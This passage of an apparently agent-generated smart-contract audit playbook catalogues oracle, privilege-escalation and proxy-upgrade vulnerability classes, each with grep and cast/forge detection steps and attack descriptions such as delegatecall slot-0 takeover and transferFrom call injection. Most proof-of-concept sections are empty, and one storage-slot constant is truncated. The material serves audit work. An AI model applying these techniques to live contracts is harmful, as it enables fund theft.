- **RUN-IT (PoC):**
  **Key assertions:** (1) floor oracle returns 2x value after simulated wash trade; (2) borrow exceeds real floor × LTV; (3) 25h-old NFT floor feed DoS's the protocol if the staleness threshold is copied from a 1h price feed. In production the wash-trade step requires an actual on-chain sale transaction on a thin-market collection.

---

### E5.23 — Chainlink Data Streams (verifier-report pull model): report freshness, fee-token, and verifier-proxy auth
- **Finds:** Chainlink Data Streams (formerly "Low-Latency Oracle", used by GMX v2, many 2024-2025 perps protocols) is a fundamentally different model from classic push Chainlink feeds (E5.1–E5.12). Users or keepers submit an off-chain signed report to an on-chain `FeeManager`/`VerifierProxy`, which verifies the report signature and charges a fee in LINK or native token. Three attack surfaces: (1) **Report freshness not validated** — the `Report` struct contains `observationsTimestamp`; if the protocol does not check `block.timestamp - observationsTimestamp <= MAX_AGE`, a keeper can replay a stale (favorable) report; (2) **Fee-token mismatch / fee DoS** — the `FeeManager` charges in LINK or a configured native-wrapped token; a protocol that does not pre-approve LINK to the `FeeManager` or does not check `IFeeManager.getFeeAndReward()` will have all `verify()` calls revert, DoS-ing the entire oracle path; (3) **Verifier-proxy auth bypass** — some protocol implementations whitelist report submitters; if the whitelist is unset (anyone can submit) AND the protocol trusts the submitted report over an existing cached price, an attacker submits a favorable report signed by themselves (not by Chainlink DON) — this only succeeds if the on-chain `VerifierProxy.verify()` signature check is bypassable, which it is NOT in the canonical Chainlink deployment, but IS in forks or custom verifier implementations.
- **Where / trigger:** Grep: `IVerifierProxy|IFeeManager|verify\(bytes|StreamsLookup|StreamsUpkeep|FeeManager|DataStreams|ILogAutomation` in any oracle, router, or liquidation contract. GMX v2 pattern: `IChainlinkDataStreamVerifier.verify(reportPayload)`. Grep: `observationsTimestamp|validFromTimestamp|expiresAt` in `Report` struct decoding. Grep: `getFeeAndReward|IFeeManager|nativeFee|linkFee` for fee-path checks.
- **Edge angle (why it hides):** Data Streams is a pull-model oracle that looks superficially like Pyth (E5.2–E5.4) but differs in key ways: (1) the report is SIGNED by the Chainlink DON (cryptographic verification, not just a timestamp check), which makes the signature-bypass vector only relevant for custom verifier forks; (2) the freshness check must target `observationsTimestamp` inside the ABI-decoded report, not the submission `block.timestamp` — implementations that check when the report was SUBMITTED rather than when it was OBSERVED have a stale-report acceptance bug; (3) the `FeeManager` integration is a distinct code path that has broken deployments in production (missing LINK approval causing silent DoS). Reviewers familiar with push Chainlink do not model the pull-verification lifecycle; reviewers familiar with Pyth pull do not model the fee-payment path.
- **Detection steps:**
  1. Identify Data Streams integration: grep `IVerifierProxy` or `StreamsLookup`. Confirm the protocol calls `verifierProxy.verify(payload)` and decodes the returned bytes as a `Report` struct.
  2. **Report freshness:** decode `Report.observationsTimestamp` — check: `require(block.timestamp - report.observationsTimestamp <= MAX_AGE)`. If absent or if the check is on `block.timestamp` (submission time) rather than `report.observationsTimestamp` (observation time): flag.
  3. **Fee-token DoS:** check: does the protocol call `feeManager.getFeeAndReward(subscriber, unverifiedReport, quoteAddress)` before `verify()`? Does it pre-approve the returned fee amount? Simulate: call `verifierProxy.verify()` on a fork without LINK approval → confirm revert.
  4. **Custom verifier:** if the protocol uses a non-Chainlink verifier (fork or custom implementation), audit the `verify()` function for signature-bypass: does it check the DON's BLS/ECDSA signature? Does it accept any report whose `feedId` matches, regardless of signer?
  5. **Report replay:** check: is the `reportTimestamp` or `nonce` tracked to prevent replaying the same favorable report across multiple blocks?
- **RUN-IT (PoC):**
  **Key assertions:** (1) `observationsTimestamp` is 2h old and the protocol accepts the report without freshness revert; (2) missing LINK approval causes all `verify()` calls to revert. For the fee-DoS test: any user-triggered oracle update fails, potentially blocking liquidations and pricing across the entire protocol.

---

## Cross-cutting notes

1. **Redstone Core (pull model) quirk**: In Redstone Core mode, the user (or relayer) injects price data into calldata, similar to Pyth pull. This creates an **adversarial selection window** identical to E5.2. The Redstone SDK enforces freshness via `require(block.timestamp - dataTimestamp <= MAX_DATA_DELAY)` but the user picks which price from within that window. Protocols using Redstone Core without commit-reveal or timestamp-binding are vulnerable to E5.2 logic. Fold into E5.2 for any protocol using Redstone Core model (not push/classic model).

2. **API3 dAPI quirk**: Self-funded dAPIs use a single beacon (single data source) vs managed dAPIs (aggregated). A protocol using self-funded dAPI is exposed to single-source failure and manipulation. The API3 documentation explicitly warns that self-funded dAPIs are "susceptible to more risk." Check: does the protocol use `IProxy(dApi).read()` from a self-funded or managed dAPI? Self-funded + low-liquidity asset = HIGH manipulation risk.

3. **E5 methods apply on non-EVM chains**:
   - **Soroban (Stellar)**: Pyth has Soroban integration — E5.4 (expo mishandling) and E5.3 (confidence interval) both apply identically.
   - **Move/Sui**: Pyth Move SDK exists — same expo + confidence issues.
   - **Clarity/Stacks**: Stacks has no native Pyth (as of 2026); oracle data is typically passed via transactions from off-chain updaters — E5.2-type adversarial selection is the dominant risk.

4. **Staleness selection (E5.2) vs standard staleness (E5.1)**: These are distinct bugs. E5.1 = no check at all. E5.2 = check present but window-width exploited by adversarial choice. Do not conflate them — E5.2 passes E5.1 checks and is missed by reviewers who stop at E5.1.

5. **Overlap with E3 (partial-update / atomicity)**: E5.2 (staleness selection) and E5.11 (fallback divergence) have partial overlap with atomicity issues — the attack window between submitting the favorable price and consuming it is an atomicity gap. Note this when both E3 and E5 are being run.

6. **E5.13–E5.18 cross-link with E8 (liquidation mechanics)**: Rate-provider manipulation (E5.13), hardcoded peg (E5.14), and LP pricing (E5.15) all create bad-debt conditions that interact with E8 (liquidation): if the collateral is over-valued, the liquidation trigger is delayed (E8.10 close-factor bypass) and the protocol may absorb bad debt via socialization (E8 E9 bad-debt). When E5.13–E5.15 are found, always cross-run E8.9/E8.10 to check whether liquidation math compounds the impact.

---

# W2-A6-v3 — E6 + E9 Deep Child Methods (v3 — R3 fixes: E9.5 drain reached, E9.10/E9.12 reframed off key-compromise, E9.15 diamondCut added)

Agent: W2-A6 (rebuilt by B5; v3 fixes by FA5)
Parents covered: E6 (Privilege-escalation via LOGIC), E9 (Proxy/init/upgrade + between-ops lifecycle windows)
Changes from v2: E9.5 RUN-IT extended to concrete drain (liquidationThreshold shift → undercollateralized liquidation); E9.10 payability reframed — key-compromise path tagged is the externally-payable path; E9.12 PoC premise purged of "key leak / social engineering," payability reframed identically; E9.15 added — EIP-2535 diamondCut upgrade-auth takeover (mirrors E9.11 schema, closes S3/R3 flag).

---

## E6 — Privilege-Escalation via LOGIC

**Parent frame:** Not the crowded "missing `onlyOwner`" — detectors flag that in 5 seconds. This cluster is the auth path that is *reachable via an unexpected route*: a `delegatecall` that reaches a write-guarded slot, a callback invoked from a token hook, a role the contract awards by logic that can be gamed, a `tx.origin` check a phishing contract bypasses, a signature the ecrecover zero-address case accepts, or a multicall that launders `msg.sender`. Priv-esc is 9.2% found / 22.9% exploited — the gap is because reviewers stop at modifiers and never chase the execution path.

> **⚠ FLOOR, not ceiling.** Before the children below, run the GENERATOR for this target: map EVERY execution path that can reach a privileged state change — do not stop at modifier presence; trace through delegatecall chains, callback re-entry, multicall laundering, token hooks, signature validation flows, role-granting conditions, role-admin graph structure, EIP-1271 auth flows, and governance vote mechanics. The children below are exemplar depth-aids proven on real exploits — NEVER the complete surface. A clean child list ≠ a clean method; keep hunting auth-acquisition routes not listed here (role-admin graph inversions, EIP-1271 unconditional-pass, flash-loan governance fast-paths, default-mapping inversions, immutable-authorization-window, etc.).

---

### E6.1 — Delegatecall-to-Arbitrary-Address → Slot-0 Takeover

- **Finds:** Attacker becomes owner/admin by making a `delegatecall` to their own contract that writes `address(attacker)` to storage slot 0 (or the owner variable) of the *caller*.
- **Where / trigger:** Any contract that accepts a user-controlled `address target` and does `target.delegatecall(...)`. Common in: router/aggregator "call helper" patterns, multicall aggregators, Diamond facet routers with permissive `callTo`, bridge executor contracts, and meta-transaction forwarders.
- **Edge angle:** Reviewers check for `delegatecall` in *libraries*, not in *user-facing aggregator flows*. The LiFi Diamond pattern routes through facet contracts via delegatecall — auditors look at facet logic, not whether the *user controls which facet is called*. Also missed in "forwarder" contracts where the delegatecall target is the `callTo` from a signed meta-tx.
- **Detection steps:**
  1. `grep -rn "delegatecall" contracts/` — collect every callsite.
  2. For each: is `target` (first arg) user-controlled, a function param, or derived from user input without an allowlist?
  3. Check the allowlist: is it an address mapping? Can it be populated by the attacker via a separate call (e.g., `registerFacet`)?
  4. Trace what storage the called contract writes. If it writes slot 0 or uses `SSTORE(0, attacker_addr)`, the owner is overwritten.
  5. Check if any `initialize` or constructor sets owner at slot 0 — same slot an attacker overwrite lands on.
- **RUN-IT (PoC):**
  Assert: `router.owner() == address(this)` after the call.

---

### E6.2 — Multicall `msg.sender` Laundering via Self-Delegatecall

- **Finds:** A contract that implements `multicall` via `delegatecall(this, ...)` lets an attacker craft a batch that executes a privileged function as `msg.sender = contract` instead of as the caller — bypassing `onlyOwner` if the contract itself is the owner/admin.
- **Where / trigger:** ERC-4626 vaults, Uniswap V3 `NonfungiblePositionManager`, Compound Governor, any contract that does `address(this).delegatecall(calls[i].data)` in a loop. Also: any protocol where `selfPermit` or `sweepToken` is gated to `address(this)` and multicall wraps it.
- **Edge angle:** Reviewers look at each function's modifier in isolation. The *combined effect* of `multicall + selfPermit + sweepToken` is almost never tested. The Uniswap V3 Periphery had this — if a token with approval callbacks calls back through multicall, the msg.sender inside the callback is the Periphery contract, not the user.
- **Detection steps:**
  1. Find `multicall` implementations: `grep -n "delegatecall(this\|delegatecall(address(this" contracts/`.
  2. List functions callable on the contract itself that check `msg.sender == address(this)` or `msg.sender == owner()` where the contract is its own admin.
  3. Check if attacker can interleave a privileged call inside the multicall batch.
  4. Check if any ERC-20 approval callbacks (`onTokenTransfer`, `tokensReceived`, `receiveFlashLoan`) can be routed back through multicall.
- **RUN-IT (PoC):**

---

### E6.3 — `tx.origin` Auth Bypass via Phishing / Interposed Contract

- **Finds:** A contract using `require(tx.origin == owner)` or `require(tx.origin == trustedAddress)` can be triggered by any contract called transitively by the owner, including a malicious contract the owner is social-engineered to call.
- **Where / trigger:** Search `tx.origin` in auth checks. Common in older vault/factory contracts, simple escrow contracts, wallet-as-EOA patterns, or contracts that predate `msg.sender` being reliable. Post EIP-7702 (Pectra, May 2025): EOA can become a smart account, `msg.sender == tx.origin` is no longer a reliable EOA check, breaking all contracts that used it as such.
- **Edge angle:** Most reviewers flag `tx.origin` as informational and stop. The *exploitability* depends on whether the tx.origin principal is a live signer who ever interacts with any dApp — which is almost always true for protocol deployers. Post-EIP-7702, contracts that check `msg.sender == tx.origin` to verify "caller is EOA" are now broken in a new way: a 7702-delegated EOA still satisfies this check but *is* now code.
- **Detection steps:**
  1. `grep -rn "tx\.origin" contracts/` — find every auth check.
  2. For each: is the protected action high-value (withdraw, upgrade, set-owner)?
  3. Check if the owner account ever signs any EIP-712 message or interacts with any protocol — phishing feasibility.
  4. Post-EIP-7702: Check if the contract uses `msg.sender == tx.origin` as an EOA guard for any permission. That guard is now bypassable.
- **RUN-IT (PoC):**
  Note: `vm.prank(addr, txOrigin)` sets both msg.sender and tx.origin separately in Foundry.

---

### E6.4 — Token-Hook Callback into Privileged Function (ERC-777 / ERC-1155 / Flash-Loan Callback)

- **Finds:** A privileged function (e.g., `setPrice`, `liquidate`, `claimReward`, `setOwner`) is callable during a token transfer callback, bypassing reentrancy guards that only cover the *outer* function, not the *callback-triggered inner path*.
- **Where / trigger:** Contracts that receive ERC-777 tokens (`tokensReceived` / `tokensToSend` hooks), ERC-1155 `onERC1155Received`, flash-loan `executeOperation` callbacks, or DEX pair `uniswapV2Call`. The key: the privileged function has no reentrancy guard (or uses a guard that was already cleared before the callback fires).
- **Edge angle:** Classic reentrancy is crowded. This variant hides because: (a) the entry point is the *token contract's* hook, not the vulnerable contract; (b) the privileged function looks safe in isolation — no reentrancy concern unless called from within a transfer; (c) reviewers check if the vulnerable function has a `nonReentrant` guard, see it does, and stop — without checking if the *callback path* hits a *different* privileged function that lacks the guard. Lendf.Me ($25M, 2020) and Cream Finance (2021) were both this pattern.
- **Detection steps:**
  1. List all token types accepted by the protocol: ERC-777? ERC-1155? Protocol-native tokens with hooks?
  2. Map every function that changes critical state (balances, prices, roles).
  3. For each: can it be reached from a `tokensReceived`, `onERC1155Received`, or flashloan callback?
  4. Check if the callback fires *between* a balance read and a balance write in the outer function.
  5. Check if `nonReentrant` is on the outer function but NOT on the callback-accessible inner function.
- **RUN-IT (PoC):**

---

### E6.5 — ecrecover Zero-Address / Signature-Malleability Auth Bypass

- **Finds:** `ecrecover` returns `address(0)` on invalid signatures. If the contract doesn't check `recovered != address(0)`, an attacker can forge auth as the zero address — or as any address if `address(0)` is initialized as a signer/operator.
- **Where / trigger:** Any `require(ecrecover(hash, v, r, s) == privilegedAddr)` without a zero-address guard. Also: contracts that use `ecrecover` directly instead of `ECDSA.recover` from OpenZeppelin. Signature replay: if nonces are missing or domain separator excludes chain ID, the same sig works on forked chains or sister deployments.
- **Edge angle:** The missing-zero-check is in every checklist. The *underchased* variant: (a) the zero address is set as a "default signer" in storage (initialized but never updated — e.g., `signer = address(0)` before admin calls `setSigner`), so any invalid sig authenticates as the signer during a window; (b) signature malleability: given `(v, r, s)`, construct `(v^1, r, secp256k1n - s)` — same message, different bytes, not in nonce-used map; (c) cross-chain replay when the domain separator doesn't include chain ID (pre-EIP-712 or incorrectly coded). Lead with these non-checklist variants; cross-ref E13.8/9 for replay overlap to avoid double-counting.
- **Detection steps:**
  1. `grep -n "ecrecover(" contracts/` — every callsite.
  2. For each: check if return value is compared against `address(0)` before use.
  3. Check if the recovered address is compared with a stored `signer` variable. Trace who sets it and when. Is it ever `address(0)` during deployment or upgrade windows?
  4. Check EIP-712 domain separator for `chainId`. Missing → cross-chain replay.
  5. Check nonce storage — per-user or global? Global nonces are griefable and can be bypassed via malleability.
- **RUN-IT (PoC):**

---

### E6.6 — Role Granted by Flawed Logic (Not a Missing Modifier)

- **Finds:** The contract's own logic awards a privileged role/flag to an attacker — not because the modifier is absent, but because the conditions under which the role is granted can be satisfied by crafted inputs, race conditions, or edge-case flows the developer didn't anticipate.
- **Where / trigger:** Role-by-stake patterns (`stakeMin → grantRole(ADMIN)`), role-by-registration (`registerAsValidator()` without uniqueness check), role-by-NFT-ownership where the NFT is transferable or mintable by an attacker, role-by-LP-balance where balance is snapshot-read and flashloan-inflatable, role-by-proposal where threshold is computed from live token price.
- **Edge angle:** Classic priv-esc tools look for missing `onlyOwner`. This class has the modifier — but the *condition to acquire the role* is exploitable. Reviews miss it because the granting function looks "normal" (checks staking amount, checks balance, checks NFT). The exploit is in the *inputs to those checks*, not the check itself.
- **Detection steps:**
  1. Find all `grantRole`, `_grantRole`, `_setOwner`, role flag assignments, and any privileged bool (`isAdmin`, `isValidator`, etc.).
  2. Trace: what conditions must be met for the assignment to happen?
  3. For each condition: can it be satisfied with flash-borrowed capital? A transferable token? A just-in-time deposit?
  4. Is the snapshot taken at the same block as the check (spot → flashloanable) or across multiple blocks (safer)?
  5. Is uniqueness enforced? Can the same attacker register twice with different addresses?
- **RUN-IT (PoC):**

---

### E6.7 — EIP-7702 Delegation Bypass (Post-Pectra, May 2025)

- **Finds:** Contracts that assume `msg.sender == tx.origin` means "caller is an EOA with no code" are broken post-EIP-7702. A 7702-delegated EOA satisfies `msg.sender == tx.origin` but now *has code* and can execute arbitrary logic within the transaction. Whitelists that check `!isContract(caller)` are bypassed by 7702 EOAs pointing to a delegate.
- **Where / trigger:** Any access control that gates on `extcodesize(msg.sender) == 0` or `msg.sender == tx.origin` to restrict callers to "plain wallets". Common in: MEV protection guards, front-running guards, anti-bot mechanisms, simple ownership checks that assumed only EOAs could be owners.
- **Edge angle:** This is a brand-new attack surface (Pectra activated May 7, 2025). Most audited contracts predate it. Auditors who haven't updated their mental model will miss the `extcodesize` guard bypass entirely. It's also hard to grep for — the guard looks valid pre-EIP-7702.
- **Detection steps:**
  1. `grep -n "extcodesize\|codesize\|isContract\|tx\.origin ==" contracts/` — find all guards.
  2. For each guard that restricts "is EOA": is the protected action high-value?
  3. Check if the guard is used for role assignment (e.g., "only EOA can be admin") — 7702 breaks this.
  4. Check if any whitelist uses `isContract(addr) == false` as a whitelist criterion.
  5. Note contracts deployed pre-May 2025 that haven't been re-audited.
- **RUN-IT (PoC):**

---

### E6.8 — Diamond / Facet Call Injection via Unguarded `callTo`

- **Finds:** Diamond proxy pattern where a facet function accepts user-controlled `callTo` + `callData` and passes them to a low-level call — allowing attacker to call any contract (including the Diamond itself) with the Diamond as `msg.sender`, bypassing facet-level auth.
- **Where / trigger:** `ILiFi.SwapData` and similar aggregator call-data structs where `callTo` is user-supplied. Any Diamond where `LibSwap.swap()` or equivalent doesn't whitelist the target contract. Meta-tx relayers where the `target` address is from user-signed data.
- **Edge angle:** Reviewers focus on "which facets exist" not "can a call be routed *outside* the facet set." The LiFi pattern lost $9.7M because `callTo` could be set to the token contract and `callData` encoded `transferFrom(victim, attacker, MAX)` — using the Diamond's existing approval as the Diamond is msg.sender. This is not reentrancy, it's call injection.
- **Detection steps:**
  1. Find all `call(callTo, callData)` where `callTo` is user-controlled.
  2. Check if the diamond has any standing approvals to ERC-20 tokens (unlimited approval from prior user interactions).
  3. Verify: can `callTo = tokenAddress` and `callData = transferFrom(user, attacker, MAX)` succeed because Diamond is approved?
  4. Check if a `callTo` allowlist exists. If so, can an attacker add entries via another facet function?
- **RUN-IT (PoC):**

---

### E6.9 — AccessControl Role-Admin Graph Misconfig

- **Finds:** A role is its own admin (`getRoleAdmin(ROLE) == ROLE`), the role-admin mapping is inverted (a lower-trust role administers a higher-trust role), `renounceRole` removes the last `DEFAULT_ADMIN_ROLE` holder (permanent governance lock), or `_setRoleAdmin` assigns an unexpected party as a role's administrator — enabling horizontal or vertical privilege escalation via the OZ AccessControl hierarchy itself.
- **Where / trigger:** OpenZeppelin `AccessControl` deployments. Grep `_setRoleAdmin\|getRoleAdmin\|DEFAULT_ADMIN_ROLE\|renounceRole`. Any contract where roles are created dynamically, granted on-chain by other contracts, or the admin hierarchy is customized beyond the OZ default.
- **Edge angle:** Reviewers check that roles are assigned correctly to the right accounts, but rarely MAP THE ADMIN GRAPH — who can grant whom. A role that is its own admin means any current holder can grant it to new holders indefinitely, with no revocation path for non-holders. The inverted pattern (OPERATOR_ROLE administers ADMIN_ROLE) creates a lateral escalation path reviewers won't see unless they explicitly call `getRoleAdmin` for every role. Renouncing the last DEFAULT_ADMIN_ROLE is a DoS-of-governance that can be triggered intentionally (by a rogue insider) or accidentally (by a deploy script that renounces too early).
- **Detection steps:**
  1. `grep -rn "_setRoleAdmin\|getRoleAdmin" contracts/` — find every custom hierarchy definition.
  2. For each role in use: call `getRoleAdmin(ROLE)` on the deployed contract. Is any role its own admin?
  3. List all current `DEFAULT_ADMIN_ROLE` holders: `contract.getRoleMemberCount(DEFAULT_ADMIN_ROLE)`. Is it 1? What account?
  4. Check if any deployment script or initialization logic calls `renounceRole(DEFAULT_ADMIN_ROLE, deployer)` after granting to a multisig — if the grant fails but the renounce succeeds, admin is permanently lost.
  5. Draw the full directed graph: for every role X, `getRoleAdmin(X) = Y`. Check for cycles, inverted authority, and sinks.
- **RUN-IT (PoC):**

---

### E6.10 — EIP-1271 Contract-Signature Auth Bypass

- **Finds:** A protocol accepts EIP-1271 smart-wallet signatures for authorization (order execution, governance proposals, permit-style approvals) but the `isValidSignature` implementation returns the magic value `0x1626ba7e` unconditionally, or can be made to do so by an attacker who controls the wallet configuration. Distinct from replay (E13.8/9): this is a live auth bypass requiring no prior valid signature — the wallet simply validates any hash as authorized.
- **Where / trigger:** Any protocol that calls `IERC1271(signer).isValidSignature(hash, sig)` and trusts the return value for auth. Grep `isValidSignature\|IERC1271\|1626ba7e`. Highest risk: order books (Seaport, 0x, CoW), Permit2-style approvals, governance systems that accept 1271 for vote delegation. Smart account / AA wallet implementations.
- **Edge angle:** Reviewers audit the ecrecover path (E6.5) but rarely examine the 1271 branch because "smart wallets handle their own validation." The protocol-side risk is: (1) not verifying the signer address is actually a deployed contract before calling 1271 (a non-contract address can be front-run to deploy a malicious wallet); (2) a Safe or AA wallet whose signers can be changed by the attacker before the auth check (front-run `addOwner` → sole signer → 1271 passes); (3) protocols that check `isValidSignature` returns truthy but not exactly `bytes4(0x1626ba7e)` (return-value truncation).
- **Detection steps:**
  1. `grep -rn "isValidSignature\|IERC1271\|1626ba7e" contracts/` — every callsite.
  2. For each: does the caller check `signer.code.length > 0` before calling 1271? (Pre-deploy front-run risk if not.)
  3. Does the caller check `returnValue == bytes4(0x1626ba7e)` exactly, or use a broader truthy check?
  4. Can an attacker deploy a contract at the `signer` address that always returns the magic value?
  5. For Safe-style signers: can the attacker become the sole signer via `addOwner` + `removeOwner` in a front-run bundle?
- **RUN-IT (PoC):**

---

### E6.11 — Flash-Loan Governance Propose-and-Execute (Beanstalk Class)

- **Finds:** A governance system whose voting power is computed from a *live token balance* (not a historical snapshot at proposal block) allows a same-transaction sequence: borrow flash loan → acquire quorum → propose malicious action → vote → execute → repay — achieving a governance takeover with zero lasting ownership of voting power. Canonical: Beanstalk $182M (April 2022), `emergencyCommit` fast-path.
- **Where / trigger:** Governor contracts without `votingDelay`, with trivially-bypassed delay, or with a *fast-path* emergency/commit function that skips the normal delay. Grep `quorum\|votingPower\|getVotes\|propose\|execute\|emergencyCommit\|commit\|fastExecute`. Check if voting-power source is `block.number` snapshot (safe) vs live balance (vulnerable).
- **Edge angle:** "Flash-loan governance" is in every checklist — reviewers check for it and assume `GovernorBravo` with `votingDelay > 0` makes it safe. The Beanstalk exploit did NOT use the standard Governor path. It used `emergencyCommit` — an internal fast-path that bypassed `votingDelay` entirely. The hidden risk is ALWAYS the FAST PATH: emergency functions, commit shortcuts, single-block quorum overrides, owner-reducible quorum, and governance pause-then-commit patterns added for "operational speed." Check ALL governance entry points, not just `propose`.
- **Detection steps:**
  1. Find all governance entry points: `propose`, `execute`, `emergencyCommit`, `commit`, `fastExecute`, `adminAction`, etc.
  2. For each: what is the minimum blocks between proposal and execution? Is there a codepath with delay=0?
  3. Check voting-power source: `getPriorVotes(account, block.number - 1)` (snapshot) vs `balanceOf(account)` (live)?
  4. Is there a flash-loan provider for the governance token? What is `maxFlashLoan()` vs `quorumVotes()`?
  5. Check if any path allows `propose` and `execute` in the same block/transaction.
- **RUN-IT (PoC):**

---

## E9 — Proxy/Init/Upgrade + Between-Ops Lifecycle Windows

**Parent frame:** The most consistently underestimated attack surface in DeFi. Bugs don't live in the logic — they live in the *transitions*: between deploy and initialize, between the old implementation and the new one, between pause and unpause, between the audited source and the deployed bytecode. Reviewers read the current implementation and declare it safe. They never model the *states the contract passes through*.

> **⚠ FLOOR, not ceiling.** Before the children below, run the GENERATOR for this target: enumerate EVERY lifecycle transition this contract can undergo — deploy / init / upgrade / migrate / pause / unpause / sunset / admin-key-rotation — and interrogate the contract state DURING each transition, not just in the final stable state. For each transition: who can trigger it? What state is observable between the triggering tx and completion? Can an attacker insert a tx in that window? The children below are exemplar depth-aids proven on real exploits — NEVER the complete surface. A clean child list ≠ a clean method; keep hunting lifecycle windows not listed here (beacon fan-out, selector clashes, parent-initializer omissions, immutables-in-proxy-context, downgrade/rollback windows, diamondCut auth, etc.).

---

### E9.1 — Uninitialized UUPS/Transparent Implementation Contract

- **Finds:** The implementation contract (the logic contract behind the proxy) is deployed but never initialized. An attacker calls `initialize()` directly on the implementation, becomes owner, then calls `upgradeToAndCall()` pointing to a malicious contract that drains proxy storage or calls `selfdestruct` (pre-Dencun) or corrupts the upgrade pointer (post-Dencun).
- **Where / trigger:** All UUPS and Transparent Upgradeable Proxy patterns where the implementation is a standalone deployed contract. OpenZeppelin recommends calling the initializer in the constructor via `_disableInitializers()` — but older deployments and many audited contracts skip this.
- **Edge angle:** Reviewers check the proxy's initialized state, not the *bare implementation contract's* address. The implementation is typically found via `StorageSlot.getAddressSlot(EIP1967_IMPL_SLOT).value`. It's a separate address the reviewer must explicitly query. Automated tools don't flag it if the proxy is initialized. Wormhole paid a $10M bounty (2022) for exactly this pattern.
- **Detection steps:**
  1. Read the proxy's EIP-1967 implementation slot: `cast storage PROXY_ADDR 0x360894a13ba1a3210667c828492db98dca3e2076e9ac949e2929e...`
  2. Check if `initialized` on the implementation contract returns 0/false: `cast call IMPL_ADDR "initialized()(uint8)"`
  3. Check if `_disableInitializers()` is called in the implementation's constructor.
  4. Check if `initialize()` on the implementation has a guard (initializer modifier or manual check).
- **RUN-IT (PoC):**
  Note: post-EIP-6780 (Dencun), selfdestruct only works within the same tx as contract deployment. The attack still works: upgrade the proxy to point to dead code, permanently bricking it.

---

### E9.2 — Re-Initialization via Upgrade (initialized Flag Reset)

- **Finds:** An upgrade resets the `initialized` storage slot to `false` (or `_initialized` counter drops), allowing `initialize()` to be called again by an attacker who front-runs the admin's re-init call.
- **Where / trigger:** Contracts that use OpenZeppelin `Initializable` and perform an upgrade that introduces a new storage variable *before* `_initialized` in the layout — shifting it to a different slot, effectively zeroing it out. Or: developer explicitly sets a new `initializedV2 = false` in storage without realizing it shares a slot with the old `initialized`. Also triggered by `reinitializer(2)` patterns where version 1 is not properly locked.
- **Edge angle:** Nobody tests what happens to `_initialized` after an upgrade. The AllianceBlock exploit (August 2024) is the canonical example: upgrade set `initialized = false` as a side effect, attacker re-called `initialize()` to reset `rewardToken`, `stakingToken`, and `rewardRate` to attacker-controlled contracts.
- **Detection steps:**
  1. Compare storage layouts between V1 and V2 implementation: `forge inspect V1 storage-layout` vs `forge inspect V2 storage-layout`.
  2. Check the slot where `_initialized` (or `initialized`) sits in V1. Does it match in V2?
  3. Check if any new variable inserted in V2 *before* the init flag shifts it.
  4. Check `reinitializer` version numbers — is there a gap that would allow re-calling a lower version?
  5. Check if the init function is callable post-upgrade before admin calls it.
- **RUN-IT (PoC):**

---

### E9.3 — Init Front-Run: Deploy-and-Initialize Not Atomic

- **Finds:** The implementation or proxy is deployed in one transaction, then initialized in a separate transaction. A bot can front-run the initialization, become the owner, and then the legitimate admin's init call reverts (already initialized), leaving an attacker-controlled contract live.
- **Where / trigger:** Any factory or deploy script that emits two transactions: `deploy()` then `initialize()`. Also: proxy factories where the user deploys via CREATE2 and then calls `initialize` as a separate tx. Safe/Gnosis factory patterns that emit the proxy address and expect the user to init it.
- **Edge angle:** Developers know this in theory but violate it in practice — especially during deployment scripts under gas pressure, or when using hardware wallets that require manual confirmation per tx. Auditors check code, not deploy scripts. Scripts live in `/scripts/` or `/deploy/`, not `/contracts/`, and are rarely reviewed.
- **Detection steps:**
  1. Read all deployment scripts: `find . -name "*.s.sol" -o -name "deploy*.js" -o -name "*.ts" | xargs grep -l "deploy\|initialize"`.
  2. Check if deploy + init are in one `run()` call (single tx) or separate calls.
  3. Check if `_disableInitializers()` is in the constructor (prevents front-run entirely).
  4. For CREATE2: is the salt predictable? Can attacker pre-compute the address and front-run?
  5. Check if the factory's `createAndInit` is atomic (both ops in one tx from factory's constructor or single call).
- **RUN-IT (PoC):**

---

### E9.4 — Proxy/Logic Storage Slot Collision (Admin Slot 0)

- **Finds:** The proxy stores the admin address at slot 0 (EIP-897 non-standard), and the logic contract also has a state variable at slot 0. When the logic contract writes slot 0, it silently overwrites the proxy admin, allowing an attacker to set slot 0 to their address and take admin control.
- **Where / trigger:** Non-EIP-1967 proxies (custom proxies, very old Zeppelin proxies pre-2020). Any proxy that doesn't use a pseudo-random slot for its admin/implementation storage. Diamond patterns where a facet has a state variable at a slot that collides with the diamond's stored facet mapping.
- **Edge angle:** EIP-1967 was standardized to fix this. But: (a) many protocols use custom/forked proxy code that predates EIP-1967; (b) new protocols that copy-paste proxy code from non-standard sources; (c) Diamond facets with their own storage variables at low slot numbers. The "Not your Type!" NDSS 2024 paper identified >1000 live contracts with this vulnerability class.
- **Detection steps:**
  1. Check proxy implementation slot: `cast storage PROXY 0x0` — if this is the admin address, it's slot-0 storage.
  2. Check logic contract's first state variable type and location: `forge inspect LogicContract storage-layout` — is slot 0 user-writeable?
  3. For Diamond: `forge inspect Facet storage-layout` — do any slots collide with the DiamondStorage struct slots?
  4. If custom proxy: read the proxy source and find where admin is stored.
- **RUN-IT (PoC):**

---

### E9.5 — Upgrade Storage-Layout Mismatch (Variable Inserted Mid-List)

- **Finds:** A new state variable is inserted *before* an existing one during an upgrade, shifting all subsequent variables to different storage slots. The new implementation reads stale/wrong data for all shifted variables — breaking accounting, access control, or price oracles.
- **Where / trigger:** Any upgradeable contract where the implementation V2 adds a variable in the middle of the struct or class (not appended at end, not using a gap). Common in team upgrades where the developer doesn't run `forge inspect storage-layout` diff. OpenZeppelin's storage gap pattern (`uint256[50] __gap`) is the mitigation — its absence is the risk.
- **Edge angle:** The bug is silent — the contract deploys successfully. No revert. No event. The mismatch only manifests when the misaligned variable is first *read after the upgrade*. Often not caught until a user reports wrong balances or an oracle returns garbage. Auditors reviewing V2 in isolation see clean code; the bug is in the *diff* between V1 and V2 layout.
- **Detection steps:**
  1. Get V1 storage layout: `forge inspect V1Implementation storage-layout`.
  2. Get V2 storage layout: `forge inspect V2Implementation storage-layout`.
  3. Compare: do all existing variables occupy the same slots? Is any variable shifted?
  4. Check for `__gap` arrays: do they decrease by the correct amount (one less slot per new variable added to them)?
  5. Script: `diff <(forge inspect V1 storage-layout --json | jq '.storage[] | "\(.slot) \(.label)"') <(forge inspect V2 storage-layout --json | jq '.storage[] | "\(.slot) \(.label)"')`
- **RUN-IT (PoC):**

---

### E9.6 — Pause → Unpause Window: State Mutated While Paused

- **Finds:** A protocol is paused to allow an "emergency fix" but functions that are NOT paused can still be called during the pause window, mutating state in ways that create an exploitable condition the moment unpausing happens.
